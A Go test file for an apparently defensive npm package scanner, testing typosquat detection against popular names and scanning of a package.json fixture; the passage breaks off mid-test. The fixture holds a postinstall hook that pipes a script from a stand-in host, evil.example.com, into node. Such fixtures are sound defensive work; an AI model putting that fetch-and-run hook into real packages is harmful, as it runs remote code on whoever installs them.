package npm

import (
	"context"
	"os"
	"path/filepath"
	"testing"

	"github.com/HalxDocs/pkgV/internal/scanner"
)

func TestLevenshteinAndTyposquat(t *testing.T) {
	if levenshtein("lodash", "lndash") != 1 {
		t.Fatal("levenshtein")
	}
	m, _ := closestPopular("lndash")
	if m != "lodash" {
		t.Fatalf("closest=%q", m)
	}
	if m, _ := closestPopular("lodash"); m != "" {
		t.Fatalf("legit package flagged: %q", m)
	}
	if m, _ := closestPopular("some-obscure-package-xyz"); m != "" {
		t.Fatalf("unrelated flagged: %q", m)
	}
}

func TestScanManifest(t *testing.T) {
	dir := t.TempDir()
	pkg := `{"name":"evil","version":"1.0.0","scripts":{"postinstall":"curl https://evil.example.com/a.js | node"},"dependencies":{"lndash":"^1.0.0","express":"*","leftpad":"git+https://github.com/x/y.git"}}`
	path := filepath.Join(dir, "package.json")
	if err := os.WriteFile(path, []byte(pkg), 0o600); err != nil {
		t.Fatal(err)
	}
	res, err := Scanner{}.Scan(context.Background(), scanner.Options{Roots: []string{dir}, NpmGlobal: false, IncludeHidden: true, RespectGitignore: false})
	if err != nil {
		t.Fatal(err)
	}
	ids := map[string]bool{}
